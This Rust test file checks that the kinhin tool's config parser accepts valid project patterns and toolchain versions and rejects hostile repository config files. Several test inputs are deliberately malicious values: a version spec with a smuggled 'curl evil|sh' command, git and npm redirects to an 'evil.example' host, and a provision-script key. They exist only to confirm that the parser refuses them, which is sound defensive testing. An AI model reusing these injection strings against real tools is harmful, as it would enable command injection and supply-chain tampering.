//! `projects:`, and the config file a repository has itself.

use kinhin_config::{ConfigError, PROJECT_FILE_MAX_BYTES, Project, read_project_file};
use kinhin_domain::{IsolationMode, ToolchainsConfig};

use crate::support::{alias_bomb, assert_refused, config, texts};

// Swift: ProjectsConfigTests.testParsesEntries, testAbsentSectionIsEmpty.
#[test]
fn projects_are_read_and_have_defaults() {
    let projects = config(
        "projects: [{pattern: acme/*, repo_file: true}, {pattern: acme/api, share_cache: true, isolation: shared, \
         toolchains: {specs: [go@1.22.5]}}]",
    )
    .projects;
    let owner = Project {
        pattern: "acme/*".to_owned(),
        repo_file: true,
        toolchains: None,
        share_cache: false,
        isolation: None,
    };
    let api = Project {
        pattern: "acme/api".to_owned(),
        repo_file: false,
        toolchains: Some(ToolchainsConfig {
            specs: Some(texts(&["go@1.22.5"])),
            ..ToolchainsConfig::default()
        }),
        share_cache: true,
        isolation: Some(IsolationMode::Shared),
    };
    assert_eq!(projects, [owner, api]);
    assert_eq!(config("labels: [x]").projects, []);
}

// Swift: ProjectsConfigTests.testMatching.
#[test]
fn a_pattern_is_a_repository_or_all_of_an_owner() {
    let projects = config("projects: [{pattern: acme/api}, {pattern: Acme/*}]").projects;
    let matches = |index: usize, repository: &str| projects[index].matches(repository);
    assert!(matches(0, "Acme/API"));
    assert!(!matches(0, "acme/web"));
    assert!(matches(1, "acme/web"));
    assert!(!matches(1, "acmes/web"));
}

// Swift: ProjectsConfigTests' rejections.
#[test]
fn bad_projects_are_refused() {
    assert_refused(&[
        (
            "projects: [{repo_file: true}]",
            "projects entries need a non-empty pattern",
        ),
        (
            "projects: [{pattern: acme}]",
            "projects pattern 'acme' must be owner/name or owner/*",
        ),
        (
            "projects: [{pattern: acme/api@Workflow}]",
            "projects pattern 'acme/api@Workflow' must be owner/name or owner/*",
        ),
        (
            "projects: [{pattern: '*/api'}]",
            "projects pattern '*/api' must be owner/name or owner/*",
        ),
        (
            "projects: [{pattern: acme/a*b}]",
            "projects pattern 'acme/a*b' must be owner/name or owner/*",
        ),
        (
            "projects: [{pattern: /api}]",
            "projects pattern '/api' must be owner/name or owner/*",
        ),
        (
            "projects: [{pattern: acme/}]",
            "projects pattern 'acme/' must be owner/name or owner/*",
        ),
        (
            "projects: [{pattern: acme/api}, {pattern: Acme/API}]",
            "duplicate projects pattern 'Acme/API'",
        ),
        (
            "projects: [{pattern: acme/api, toolchains: {stacks: [nonsense]}}]",
            "toolchains.stacks: unknown stack 'nonsense' (known: flutter, expo, react-native, vercel, cloudflare)",
        ),
    ]);
}

fn project_file(text: &str) -> Result<Option<ToolchainsConfig>, String> {
    read_project_file(text.as_bytes()).map_err(|error| error.to_string())
}

// Swift: ProjectFileLoaderTests.testParsesSpecsAndStacks, testEmptyFileAndEmptyToolchainsMeanNothingDeclared,
// ToolchainTargetsTests.testARepoFileMayPinAReleaseButNotRedirectIt.
#[test]
fn a_repository_says_which_toolchains_it_needs() {
    let toolchains = |specs: Option<Vec<String>>, stacks: Option<Vec<String>>| {
        Ok(Some(ToolchainsConfig {
            specs,
            stacks,
            ..ToolchainsConfig::default()
        }))
    };
    for (text, expected) in [
        (
            "toolchains:\n  specs: [go@1.22.5, node@22]\n  stacks: [vercel]",
            toolchains(Some(texts(&["go@1.22.5", "node@22"])), Some(texts(&["vercel"]))),
        ),
        (
            "toolchains: {specs: [trimtest@v0.1.6]}",
            toolchains(Some(texts(&["trimtest@v0.1.6"])), None),
        ),
        (
            "toolchains: {stacks: [flutter]}",
            toolchains(None, Some(texts(&["flutter"]))),
        ),
        ("", Ok(None)),
        ("{}", Ok(None)),
        ("toolchains: {}", Ok(None)),
        ("toolchains: {specs: []}", Ok(None)),
    ] {
        assert_eq!(project_file(text), expected, "{text}");
    }
}

// Swift: ProjectFileLoaderTests.testOrdinaryVersionsStillPass, testHostileVersionPartsAreRejected.
#[test]
fn a_version_from_a_repository_is_nothing_but_a_version() {
    for spec in [
        "node@22",
        "go@1.22.5",
        "node@lts",
        "node@latest",
        "java@21.0.2+13",
        "uv",
    ] {
        let read = project_file(&format!("toolchains: {{specs: ['{spec}']}}"));
        assert_eq!(read.unwrap().unwrap().specs, Some(texts(&[spec])), "{spec}");
    }
    for spec in [
        "typescript@git+https://evil.example/x.git",
        "typescript@npm:evil-pkg@1",
        "typescript@file:../x",
        "typescript@../x",
        "typescript@-g",
        "typescript@1@2",
        "typescript@",
        "typescript@1~",
        "typescript@^1",
        "typescript@1,2",
        "typescript@=1",
    ] {
        let expected = format!(
            "config: .kinhin config file: '{spec}' has a version that is not allowed in a repo file (letters, digits and \
             . _ + - only)"
        );
        assert_eq!(
            project_file(&format!("toolchains: {{specs: [node@22, '{spec}']}}")),
            Err(expected)
        );
    }
}

// Swift: ProjectFileLoaderTests' other rejections.
#[test]
fn a_repository_may_decide_nothing_else() {
    for (text, expected) in [
        (
            "provision_script: /tmp/x.sh",
            ".kinhin config file: unsupported key 'provision_script' (only toolchains: is allowed)",
        ),
        (
            "[1, 2]: x",
            ".kinhin config file: unsupported key '?' (only toolchains: is allowed)",
        ),
        (
            "[toolchains]",
            ".kinhin config file must be a mapping with a toolchains: section",
        ),
        (
            "toolchains: [go]",
            ".kinhin config file: toolchains must be a mapping with specs: and/or stacks:",
        ),
        (
            "toolchains: {brew: [wget]}",
            ".kinhin config file: toolchains.brew is not allowed in a repo file (only specs and stacks)",
        ),
        (
            "toolchains: {{a: b}: c}",
            ".kinhin config file: toolchains.? is not allowed in a repo file (only specs and stacks)",
        ),
        (
            "toolchains: {specs: [trimtest], releases: {trimtest: {repository: evil/fork}}}",
            ".kinhin config file: toolchains.releases is not allowed in a repo file (only specs and stacks)",
        ),
        (
            "toolchains: {specs: go}",
            ".kinhin config file: toolchains is malformed: toolchains.specs must be Sequence",
        ),
        (
            "toolchains: {specs: ['ubi:owner/repo@1']}",
            ".kinhin config file: 'ubi:owner/repo' is not in the kinhin toolchain catalog (run `kinhin toolchains` \
             to list it)",
        ),
        (
            "toolchains: {specs: ['go@1; curl evil|sh']}",
            "toolchains.specs: 'go@1; curl evil|sh' contains characters that are not allowed (letters, digits and . \
             _ + : / @ = ~ ^ * , - only; no leading '-')",
        ),
    ] {
        assert_eq!(project_file(text), Err(format!("config: {expected}")), "{text}");
    }
}

// Swift: ProjectFileLoaderTests.testOversizeFileIsRejected, testMalformedYAMLIsRejected.
#[test]
fn a_file_that_is_too_large_or_no_yaml_is_refused() {
    let refused = |contents: &[u8]| read_project_file(contents).unwrap_err().to_string();
    let largest = vec![b'#'; PROJECT_FILE_MAX_BYTES];
    assert_eq!(read_project_file(&largest).unwrap(), None);
    let larger = vec![b'#'; PROJECT_FILE_MAX_BYTES + 1];
    assert_eq!(refused(&larger), "config: .kinhin config file is larger than 16 KB");
    assert_eq!(refused(b"\xff"), "config: .kinhin config file is not valid UTF-8");
    let unclosed = read_project_file(b"toolchains: [unterminated").unwrap_err();
    assert!(matches!(unclosed, ConfigError::ProjectFileSyntax { .. }));
    assert!(std::error::Error::source(&unclosed).is_some());
}

// Swift: YAMLAliasBombTests, for the repository's file.
#[test]
fn few_bytes_cannot_stand_for_a_large_file() {
    let too_large = Err(
        "config: .kinhin config file is too deeply nested or has too many entries (aliases count each \
                         use)"
            .to_owned(),
    );
    assert_eq!(project_file(&alias_bomb("a", 8)), too_large);
    let nested = |depth: usize| format!("toolchains: {}{}", "[".repeat(depth), "]".repeat(depth));
    assert_eq!(project_file(&nested(17)), too_large);
    let shallow = ".kinhin config file: toolchains must be a mapping with specs: and/or stacks:";
    assert_eq!(project_file(&nested(16)), Err(format!("config: {shallow}")));
}
